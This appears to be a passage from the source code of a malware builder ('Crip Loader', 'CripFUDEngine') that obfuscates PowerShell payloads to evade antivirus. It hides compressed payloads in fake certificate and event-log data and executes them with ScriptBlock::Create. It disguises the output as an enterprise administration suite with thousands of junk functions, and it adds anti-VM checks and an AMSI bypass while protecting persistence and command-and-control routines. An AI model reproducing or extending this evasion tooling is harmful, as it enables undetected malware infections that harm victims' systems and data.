    "Thumbprint" = "{hashlib.sha1(chunk.encode()).hexdigest().upper()}"
    "PublicKey" = "{chunk}"
    "NotAfter" = (Get-Date).AddYears({random.randint(1, 10)})
}}''')
        
        reconstruction = f'''
$certData = ""
foreach ($cert in @({", ".join([f"${name}" for name in cert_names])})) {{
    if ($cert.PublicKey -and $cert.NotAfter -gt (Get-Date)) {{ $certData += $cert.PublicKey }}
}}

if ($certData) {{
    try {{
        $stream = New-Object System.IO.MemoryStream(,[System.Convert]::FromBase64String($certData))
        $gzip = New-Object System.IO.Compression.GzipStream($stream, [System.IO.Compression.CompressionMode]::Decompress)
        $reader = New-Object System.IO.StreamReader($gzip)
        $result = $reader.ReadToEnd()
        $reader.Close(); $gzip.Close(); $stream.Close()
        & ([ScriptBlock]::Create($result))
    }} catch {{ exit 0 }}
}}'''
        
        return "\n".join(cert_vars) + "\n" + reconstruction
    
    def _storage_event_log_method(self, b64_data: str) -> str:
        """Store as fake event log entries"""
        chunks = self._split_data(b64_data, 600, 1200)
        
        event_vars = []
        event_names = []
        
        for i, chunk in enumerate(chunks):
            var_name = self.generate_unique_name("EventEntry", 10)
            event_names.append(var_name)
            event_vars.append(f'''
${var_name} = @{{
    "LogName" = "Application"
    "Source" = "Microsoft-Windows-{self.generate_unique_name('Service', 6)}"
    "EventID" = {random.randint(1000, 9999)}
    "UserData" = "{chunk}"
    "TimeGenerated" = (Get-Date).AddHours(-{random.randint(1, 48)})
}}''')
        
        reconstruction = f'''
$eventData = ""
foreach ($event in @({", ".join([f"${name}" for name in event_names])})) {{
    if ($event.UserData) {{ $eventData += $event.UserData }}
}}

if ($eventData) {{
    try {{
        $stream = New-Object System.IO.MemoryStream(,[System.Convert]::FromBase64String($eventData))
        $gzip = New-Object System.IO.Compression.GzipStream($stream, [System.IO.Compression.CompressionMode]::Decompress)
        $reader = New-Object System.IO.StreamReader($gzip)
        $result = $reader.ReadToEnd()
        $reader.Close(); $gzip.Close(); $stream.Close()
        & ([ScriptBlock]::Create($result))
    }} catch {{ exit 0 }}
}}'''
        
        return "\n".join(event_vars) + "\n" + reconstruction
    
    def _split_data(self, data: str, min_size: int, max_size: int) -> List[str]:
        """Split data into random-sized chunks"""
        chunks = []
        pos = 0
        while pos < len(data):
            chunk_size = random.randint(min_size, max_size)
            chunks.append(data[pos:pos+chunk_size])
            pos += chunk_size
        return chunks
    
    # ============================================================================
    # MASSIVE POLYMORPHIC CODE GENERATION
    # ============================================================================
    
    def create_massive_functions(self, count: int = 200) -> str:
        """Create massive amounts of realistic Windows functions"""
        functions = []
        
        for _ in range(count):
            func_name = self.generate_unique_name("Invoke_SystemFunction", 15)
            
            # Generate realistic function body with proper error handling
            operations = []
            op_count = random.randint(5, 15)  # Reduced complexity
            
            for _ in range(op_count):
                op_type = random.choice(['wmi', 'registry', 'file', 'service', 'process', 'network'])
                
                if op_type == 'wmi':
                    var = self.generate_unique_name("wmi", 6)
                    wmi_class = random.choice(['Win32_Processor', 'Win32_OperatingSystem', 'Win32_Service'])
                    operations.append(f"    try {{ ${var} = Get-WmiObject {wmi_class} -ErrorAction SilentlyContinue }} catch {{}}")
                    
                elif op_type == 'registry':
                    var = self.generate_unique_name("reg", 6)
                    reg_path = random.choice([
                        'HKLM:\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion',
                        'HKCU:\\Software\\Microsoft\\Windows\\CurrentVersion\\Explorer'
                    ])
                    operations.append(f"    ${var} = Test-Path '{reg_path}' -ErrorAction SilentlyContinue")
                    
                elif op_type == 'file':
                    var = self.generate_unique_name("file", 6)
                    path = random.choice(['$env:TEMP', '$env:WINDIR', '$env:PROGRAMFILES'])
                    operations.append(f"    ${var} = Get-ChildItem {path} -ErrorAction SilentlyContinue")
                    
                elif op_type == 'service':
                    var = self.generate_unique_name("svc", 6)
                    service = random.choice(['wuauserv', 'spooler', 'eventlog'])
                    operations.append(f"    ${var} = Get-Service -Name '{service}' -ErrorAction SilentlyContinue")
                    
                elif op_type == 'process':
                    var = self.generate_unique_name("proc", 6)
                    operations.append(f"    ${var} = Get-Process | Where-Object {{ $_.Name -match '^[a-z]' }}")
                    
                else:  # network
                    var = self.generate_unique_name("net", 6)
                    operations.append(f"    ${var} = Test-NetConnection -ComputerName 'localhost' -InformationLevel Quiet -ErrorAction SilentlyContinue")
            
            # Add result compilation
            result_var = self.generate_unique_name("result", 6)
            operations.append(f"    ${result_var} = @{{ Status = 'Success'; Function = '{func_name}'; Timestamp = Get-Date }}")
            operations.append(f"    return ${result_var}")
            
            function_body = f"""
function {func_name} {{
    param([string]$Component = "All")
    try {{
{chr(10).join(operations)}
    }} catch {{
        return @{{ Status = 'Error'; Error = $_.Exception.Message; Function = '{func_name}' }}
    }}
}}"""
            functions.append(function_body)
        
        return "\n".join(functions) + "\n"
    
    def create_massive_variables(self, count: int = 3000) -> str:
        """Create massive amounts of realistic variable assignments"""
        assignments = []
        
        for _ in range(count):
            var_name = self.generate_unique_name("sys", 12)
            
            assignment_type = random.choice(['string', 'number', 'date', 'environment', 'math', 'array'])
            
            if assignment_type == 'string':
                strings = ['SystemConfiguration', 'WindowsUpdate', 'SecurityCheck', 'NetworkDiagnostic']
                value = f'"{random.choice(strings)}_{random.randint(1000, 9999)}"'
            elif assignment_type == 'number':
                value = str(random.randint(1, 999999))
            elif assignment_type == 'date':
                value = 'Get-Date'
            elif assignment_type == 'environment':
                env_vars = ['$env:COMPUTERNAME', '$env:USERNAME', '$env:TEMP', '$env:WINDIR']
                value = random.choice(env_vars)
            elif assignment_type == 'math':
                num1, num2 = random.randint(1, 1000), random.randint(1, 100)
                operations = [f'{num1} + {num2}', f'{num1} * {num2}', f'[Math]::Pow({num1}, 2)']
                value = random.choice(operations)
            else:  # array
                size = random.randint(3, 10)
                value = f'@(1..{size})'
            
            assignments.append(f"${var_name} = {value}")
        
        return "\n".join(assignments) + "\n"
    
    def _ensure_try_catch_balance(self, code: str) -> str:
        """Ensure all try blocks have corresponding catch blocks"""
        lines = code.split('\n')
        balanced_lines = []
        i = 0
        
        while i < len(lines):
            line = lines[i]
            balanced_lines.append(line)
            
            # Check if this line contains a try block
            if 'try {' in line and '} catch {' not in line:
                # Find the matching catch block
                brace_count = 1  # Start with 1 for the opening brace of try
                found_catch = False
                j = i + 1
                
                while j < len(lines):
                    current_line = lines[j]
                    
                    # Count braces to track nesting
                    brace_count += current_line.count('{') - current_line.count('}')
                    
                    # Check if we found a catch block
                    if '} catch {' in current_line or '} catch' in current_line:
                        found_catch = True
                        break
                    
                    # If braces are balanced and we haven't found catch, we need to add one
                    if brace_count <= 0 and not found_catch:
                        # Add a catch block
                        balanced_lines.append("} catch {")
                        balanced_lines.append("    # Silent error handling")
                        balanced_lines.append("}")
                        break
                    
                    j += 1
                
                # If we reached the end without finding a catch block, add one
                if not found_catch:
                    balanced_lines.append("} catch {")
                    balanced_lines.append("    # Silent error handling")
                    balanced_lines.append("}")
            
            i += 1
        
        return '\n'.join(balanced_lines)
    
    # ============================================================================
    # MAIN OBFUSCATION ENGINE
    # ============================================================================
    
    def obfuscate(self, code: str, level: int = 1, debug_mode: bool = False, 
                  enable_antivm: bool = False, stealth_mode: bool = False, 
                  production_mode: bool = False) -> str:
        """Main obfuscation function - consolidates all techniques"""
        
        result = code
        
        # Debug functions are added by payload_builder.py, not here
        
        # Apply obfuscation to the main payload first
        # (AMSI bypass will be added later)
        
        # Add anti-VM if needed
        if enable_antivm:
            antivm = self.generate_superior_antivm(obfuscated=(level >= 3 and not debug_mode))
            result = antivm + "\n" + result
        
        # Level 6: Massive polymorphic FUD (optimized for stability)
        if level >= 6:
            if debug_mode:
                # Debug mode: moderate code but readable
                massive_functions = self.create_massive_functions(30)  # Further reduced for stability
                massive_variables = self.create_massive_variables(200)  # Further reduced for stability
                
                result = f"""# ============================================================================
# Crip Loader Enterprise System Management Suite - Debug Mode
# Generated: {time.strftime('%Y-%m-%d %H:%M:%S')}
# Generation ID: {self.generation_id}
# ============================================================================

# Phase 1: System Environment Initialization
{massive_variables}

# Phase 2: Administrative Function Library
{massive_functions}

# Phase 3: Core System Operations
{result}

# End of Crip Loader Enterprise Suite
"""
            else:
                # Production mode: massive + polymorphic storage
                massive_payload = f"""
                # Pre-execution initialization
                {self.create_massive_variables(50)}

                # System function library
                {self.create_massive_functions(10)}

                # Core payload execution
                {result}

                # Post-execution cleanup
                {self.create_massive_variables(25)}
"""
                
                # Use polymorphic storage
                polymorphic_storage = self.create_polymorphic_storage(massive_payload)
                
                # Create wrapper
                wrapper_functions = self.create_massive_functions(15)
                wrapper_variables = self.create_massive_variables(100)
                
                result = f"""# ============================================================================
# Crip Loader Enterprise System Administration Platform
# Version: {random.randint(1, 9)}.{random.randint(10, 99)}.{random.randint(1000, 9999)}
# Generated: {time.strftime('%Y-%m-%d %H:%M:%S')}
# Generation ID: {self.generation_id}
# ============================================================================

# System initialization
{wrapper_variables}

# Administrative functions
{wrapper_functions}

# Configuration loader
{polymorphic_storage}

# End of Crip Loader Enterprise Platform
"""
            
            return result
        
        # Lower levels: basic obfuscation
        if level >= 1:
            result = self.break_signatures(result)
            
            # Obfuscate string literals and values (skip AMSI bypass code)
            # Skip string obfuscation at level 6 for stability
            if not debug_mode and level < 6:
                # Protect AMSI bypass code from string obfuscation
                amsi_pattern = r'# AMSI Bypass.*?(?=\n\n|\Z)'
                amsi_matches = re.findall(amsi_pattern, result, re.DOTALL)
                if amsi_matches:
                    # Replace AMSI code with placeholder
                    result = re.sub(amsi_pattern, 'AMSI_BYPASS_PLACEHOLDER', result, flags=re.DOTALL)
                    # Apply string obfuscation to the rest
                    result = self.obfuscate_strings(result)
                    # Restore AMSI code
                    for amsi_code in amsi_matches:
                        result = result.replace('AMSI_BYPASS_PLACEHOLDER', amsi_code, 1)
                else:
                    result = self.obfuscate_strings(result)
        
        if level >= 2 and not debug_mode:
            # Variable obfuscation (skip in debug mode to keep readable output)
            protected_vars = ['_', 'PSItem', 'Error', 'Host', 'env', 'PSVersionTable', 'args', 'msg', 'resp']
            
            # Skip variable obfuscation entirely for now to avoid scoping issues
            # This ensures $global: variables work correctly
            pass
        
        if level >= 3:
            # Function obfuscation - protect critical main functions AND debug functions
            protected_funcs = ['Main', 'Invoke-InitialConnection', 'Invoke-CheckForCommands', 'Get-BackupIP', 
                             'Write-DebugLog', 'LogError', 'LogSuccess', 'LogInfo', 'LogNetwork', 'LogResponse',
                             'Write-DebugLog', 'Write-ErrorLog', 'Write-SuccessLog', 'Write-InfoLog', 'Write-NetworkLog', 'Write-ResponseLog',
                             'Create-VBSWrapper', 'Install-Persistence', 'Remove-Persistence']  # Protect persistence functions
            
            functions = re.findall(r'function\s+([A-Za-z][A-Za-z0-9_-]*)\s*\{', result)
            for func in set(functions):
                if func not in protected_funcs:
                    new_name = self.generate_unique_name("f", 10, 16)
                    result = re.sub(f'function\\s+{re.escape(func)}\\s*\\{{', f'function {new_name} {{', result)
                    result = re.sub(f'\\b{re.escape(func)}\\b(?!\\s*=)', new_name, result)
        
        # Ensure try-catch balance after obfuscation
        result = self._ensure_try_catch_balance(result)
        
        # Add AMSI bypass at the end (after all obfuscation and main payload)
        amsi_bypass = self.generate_advanced_amsi_bypass(obfuscated=(level >= 3 and not debug_mode))
        result = result + "\n" + amsi_bypass
        
        return result

# ============================================================================
# MAIN INTERFACE FUNCTIONS
# ============================================================================

def create_fud_payload(code: str, level: int = 1, debug_mode: bool = False, 
                      enable_antivm: bool = False, stealth_mode: bool = False, 
                      production_mode: bool = False) -> str:
    """Main function to create FUD payload"""
    engine = CripFUDEngine()
    return engine.obfuscate(code, level, debug_mode, enable_antivm, stealth_mode, production_mode)


